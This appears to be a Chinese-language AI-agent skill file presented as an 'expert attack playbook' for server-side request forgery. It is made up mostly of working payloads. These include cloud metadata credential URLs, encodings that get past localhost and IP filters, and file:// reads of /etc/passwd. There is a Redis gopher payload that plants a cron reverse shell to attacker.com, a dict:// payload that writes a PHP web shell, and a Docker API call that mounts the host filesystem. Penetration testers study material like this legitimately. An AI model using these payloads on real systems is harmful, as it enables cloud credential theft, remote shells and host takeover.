---
name: ssrf-server-side-request-forgery
description: >-
  服务端会按用户可控 URL/地址发起请求时，验证 SSRF、绕过黑名单与协议限制的取 URL 面时用。
category: web
layer: technique
tags: [technique, web, ssrf, request, forgery]
---

# 技能：服务端请求伪造（SSRF）— 专家攻击剧本

> **加载判据**：专家级 SSRF 技术。
## 0. 快速开始

### 扩展场景

需要时也可加载 [SCENARIOS.md](./SCENARIOS.md)：
- WebLogic SSRF（CVE-2014-4210）—— `uddiexplorer/SearchPublicRegistries.jsp` + `operator` 参数 + `%0D%0A` CRLF 注入 Redis 命令
- SSRF → 内部 Redis → 写入 crontab 反弹 shell 的完整 payload 链
- DNS Rebinding 深入剖析 —— TTL=0 技巧、首次合法→第二次内部的解析、`rbndr.us` 服务
- Kubernetes SSRF（CVE-2020-8555）及通过 DNS rebinding 绕过（CVE-2020-8562）
- 通过 PDF/截图生成器实施 SSRF —— HTML-to-PDF 中的 `<iframe>` 与 `<img>`
- Gopher 协议完整 TCP 注入 —— 通过 Gopherus 构造 Redis、MySQL、FastCGI payload
- 用于过滤绕过的 URL 解析器混淆 —— `#@`、`\@`、`%00@`、IPv6 映射 IPv4

### 高级参考

需要时也可加载 [URL_PARSER_TRICKS.md](./URL_PARSER_TRICKS.md)：
- URL 解析器差异对照表：Python urllib vs requests vs Java URL vs PHP parse_url vs Node url.parse vs Go net/url
- 完整的云元数据端点目录（AWS IMDSv1/v2、GCP、Azure、DigitalOcean、Alibaba Cloud、Oracle Cloud、Kubernetes、Hetzner、OpenStack）
- 针对 Redis、MySQL、SMTP、FastCGI、Memcached 的 gopher:// payload 配方（含编码规则）
- DNS Rebinding 详细攻击流程，含 TTL 操纵与 TOCTOU 分析
- PDF/wkhtmltopdf/WeasyPrint/Chrome headless/PhantomJS 的 SSRF 模式与数据外传技巧

如果你刚发现一个会抓取 URL 的参数，可在此直接做首轮确认。

### 首轮 payload

```text
http://127.0.0.1/
http://localhost/
http://169.254.169.254/latest/meta-data/
http://[::1]/
http://127.1/
```

### 主机校验绕过家族

| 校验类型 | 尝试 |
|---|---|
| 阻止 `localhost` 字符串 | `127.0.0.1`、`127.1`、`[::1]` |
| 只阻止直接 IP | 内部 DNS 名称、十进制/八进制/十六进制 IP 形式 |
| 按前缀白名单 | 用户名部分、子域名混淆、重定向链 |
| 跟随重定向 | 先访问 benign 外部 URL 再重定向到内部目标 |
| 解析一次、抓取两次 | 混合编码或 DNS rebinding 风格的目标 |

### 协议路由

| 目标 | 协议 / 目标地址 |
|---|---|
| 云凭据 | 元数据 HTTP 端点 |
| 内部 HTTP 管理后台 | `http://127.0.0.1:port/` |
| Redis / 原始 TCP 式滥用 | `gopher://` |
| 本地文件读取候选 | `file://` |
| 字典 / banner 测试 | `dict://` |

### 盲 SSRF：针对内部地址的时间旁路

当响应中没有可利用的正文差异时，测量访问已知外部 URL 与回环/私有目标（`127.0.0.1`、`172.16.x.1`、`192.168.1.1`）的耗时差异。稳定的跃变 —— 例如外部 0.3s → 回环 1.1s → 被过滤的私有主机 6s 以上 —— 证明抓取是从服务端发起的。搭配唯一的 DNSLog token 以排除客户端解析；在声称内网可达之前，先用端口扫描确认。
## 1. 发现 SSRF 攻击面

寻找**任何包含 DNS 名称、IP 地址或 URL 的参数**：

```
loc=           url=        path=         endpoint=
imageUrl=      dest=       redirect=     uri=
callback=      load=       file=         resource=
link=          src=        data=         ref=
```

**较隐蔽的 SSRF 载体**：
- PDF/截图生成（要抓取的 URL）
- Webhook 配置字段
- 通过 URL 导入/导出（CSV 导入、RSS/Atom feed）
- OAuth 重定向 URI（有时会触发服务端抓取）
- 代理链中的 `X-Forwarded-Host` / `X-Real-IP` 头
- 带外部实体的 XML `DOCTYPE`（`file://`、`http://`）
- GraphQL `@link` 指令（federation）
- 会解析 `<link>` 预加载头的 Content-Type: `text/html` 页面
## 2. 基础确认方法论

```
Step 1: Supply your Burp Collaborator / interact.sh URL
        → 检查服务端是否发起出站连接（确认完整 SSRF）

Step 2: If no callback → test time-based (open port = fast, closed = slow/reset):
        Compare response time for:
        http://192.168.1.1:22   （可能开放 → 快）
        http://192.168.1.1:9999 （可能关闭 → 慢/超时）

Step 3: Try accessing localhost services:
        http://127.0.0.1:8080
        http://127.0.0.1:22
        http://127.0.0.1:6379  （Redis）
        http://127.0.0.1:9200  （Elasticsearch）
        http://127.0.0.1:5984  （CouchDB）
        http://127.0.0.1:2375  （Docker daemon —— 严重！）
        http://127.0.0.1:4840  （内部管理后台）
```## 3. 云元数据端点 —— 必试

### AWS EC2 IMDSv1（无需认证 —— 严重）
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
```

### AWS IMDSv2（需要 token —— 但检查 SSRF 能否获取 token）
```
Step 1: PUT http://169.254.169.254/latest/api/token
        Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
Step 2: GET http://169.254.169.254/latest/meta-data/
        Header: X-aws-ec2-metadata-token: TOKEN
```
**如果 SSRF 支持自定义 header → 即可完整绕过 IMDSv2**。

### Google Cloud
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
Headers: Metadata-Flavor: Google
```

### Azure
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
Headers: Metadata: true
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/
```

### Alibaba Cloud
```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

### Kubernetes Service Account
```
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
http://kubernetes.default.svc/api/v1/namespaces/default/secrets
```## 4. IP 地址过滤绕过技术

当 `169.254.169.254`、`127.0.0.1`、`localhost` 被阻止时：

### Localhost 变体
```
127.0.0.1
127.1
127.0.1
127.000.000.001    ← 八进制填充
0x7f000001         ← 十六进制
2130706433         ← 十进制（0x7f000001）
0177.0000.0000.0001  ← 八进制
[::]               ← IPv6 回环
[::1]              ← IPv6 回环
[::ffff:127.0.0.1] ← IPv4 映射 IPv6
```

### 169.254.169.254 变体
```
169.254.169.254
2852039166               ← 十进制
0xa9fea9fe               ← 十六进制
0251.0376.0251.0376      ← 八进制
[::ffff:169.254.169.254] ← IPv6
169.254.169.254.nip.io   ← DNS rebinding 服务
```

### 私有网段
```
10.0.0.0/8
172.16.0.0/12
192.168.0.0/16
fc00::/7  ← IPv6 私有地址
```

### 通过 DNS 输入绕过过滤
如果过滤检查的是 DNS 解析后的 IP（而非主机名）：
```
http://attacker.com/  ← DNS A 记录指向 169.254.169.254
```
使用 DNS rebinding：初次查询返回合法 IP → 通过过滤 → 第二次请求返回内部 IP。
## 5. URL 协议攻击

当 `http://` 被允许或过滤较弱时：

```
file:///etc/passwd
file:///proc/self/environ
file:///proc/net/arp   ← 暴露内网 ARP 表
file:///proc/net/tcp   ← 打开的网络连接

dict://127.0.0.1:6379/INFO   ← 用 dict:// 执行 Redis INFO 命令

gopher://127.0.0.1:6379/_INFO%0d%0a   ← 通过 gopher 操作 Redis
gopher://127.0.0.1:9200/   ← Elasticsearch

sftp://attacker.com:11111/   ← 触发 SFTP 连接（credential hash）
ldap://attacker.com:389/     ← 触发 LDAP bind
ftp://attacker.com/          ← 触发 FTP 连接
```

### Redis Gopher SSRF（可实现完整 RCE）
```
gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2456%0D%0A%0D%0A%0A%0A*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0A%0A%0A%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```## 6. 盲 SSRF 检测

当响应不回显抓取到的内容时：

1. **Burp Collaborator / interact.sh**：检查是否有来自服务端的 DNS + HTTP 请求
2. **Pingback/webhook 滥用**：把应用自身的 webhook 配置指向你的 URL
3. **时序分析**：内部开放端口与关闭端口的响应时间差异
4. **错误分析**："host not found" 与 "connection refused" 与 "timeout" 的不同错误信息可揭示内网拓扑
## 7. 内部服务利用

### Docker API（2375 未认证）
```
http://127.0.0.1:2375/v1.24/containers/json      ← 列出容器
http://127.0.0.1:2375/v1.24/images/json          ← 列出镜像
# 创建特权容器 → 逃逸到宿主机：
POST http://127.0.0.1:2375/v1.24/containers/create
{"Image":"alpine","Cmd":["cat","/etc/shadow"],"HostConfig":{"Binds":["/:/host"]}}
```

### Elasticsearch（9200 默认无认证）
```
http://127.0.0.1:9200/_cat/indices
http://127.0.0.1:9200/.kibana/_search
http://127.0.0.1:9200/INDEX_NAME/_search?q=*
```

### Redis（6379 —— 通常无认证）
```
dict://127.0.0.1:6379/CONFIG:SET:dir:/var/www/html
dict://127.0.0.1:6379/CONFIG:SET:dbfilename:shell.php
dict://127.0.0.1:6379/SET:key:<?php system($_GET[c]);?>
dict://127.0.0.1:6379/BGSAVE
```

### 内部管理后台
```
http://127.0.0.1:8080/admin
http://127.0.0.1:8443/admin
http://127.0.0.1:9000/actuator   ← Spring Boot actuator（暴露的端点）
http://127.0.0.1:9000/actuator/env
http://127.0.0.1:9000/actuator/heapdump
```## 8. SSRF + 过滤绕过决策树

```
SSRF parameter found?
├── 直接尝试 http://169.254.169.254/ → 被阻止？
│   ├── 尝试十进制/十六进制/八进制变体
│   ├── 尝试 IPv6 变体 [::ffff:169.254.169.254]
│   ├── 尝试 DNS rebinding（nip.io、自定义 NS）
│   └── 尝试重定向：attacker.com → 169.254.169.254（302）
│
├── 尝试 http://127.0.0.1/ → 被阻止？
│   ├── 尝试 127.1 / 127.0.1 / 0x7f000001 / 2130706433
│   ├── 尝试 localhost → 可能未被阻止
│   └── 尝试 IPv6 [::1]
│
├── 允许哪些协议？
│   ├── dict:// → 测试 Redis、Memcached
│   ├── gopher:// → 完整 TCP 数据注入（针对 Redis/SMTP）
│   ├── file:// → 本地文件读取
│   └── sftp:// ldap:// ftp:// → 网络交互
│
└── 盲 SSRF → 使用 Burp Collaborator
    └── 仅 DNS → 使用 DNS rebinding 或带 OOB DNS 的 SSRF
```## 9. SSRF 过滤器的思维模式

来自 zseano 的方法论：**如果开发者只直接过滤 `169.254.169.254`，却没有过滤 `http://169.254.169.254/latest/meta-data`（完整路径）**，或者忘了：
- IPv6 等价形式  
- 解析到内部 IP 的 DNS 名称
- 重定向链（服务端跟随 302 到内部 IP）

**经典缺口**：应用过滤了 `127.0.0.1`，却没过滤 `127.1`、`[::1]` 或 `localhost`。

**通过 XML 实现应用层 SSRF**（当应用解析 XML 时）：
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<request>&xxe;</request>
```
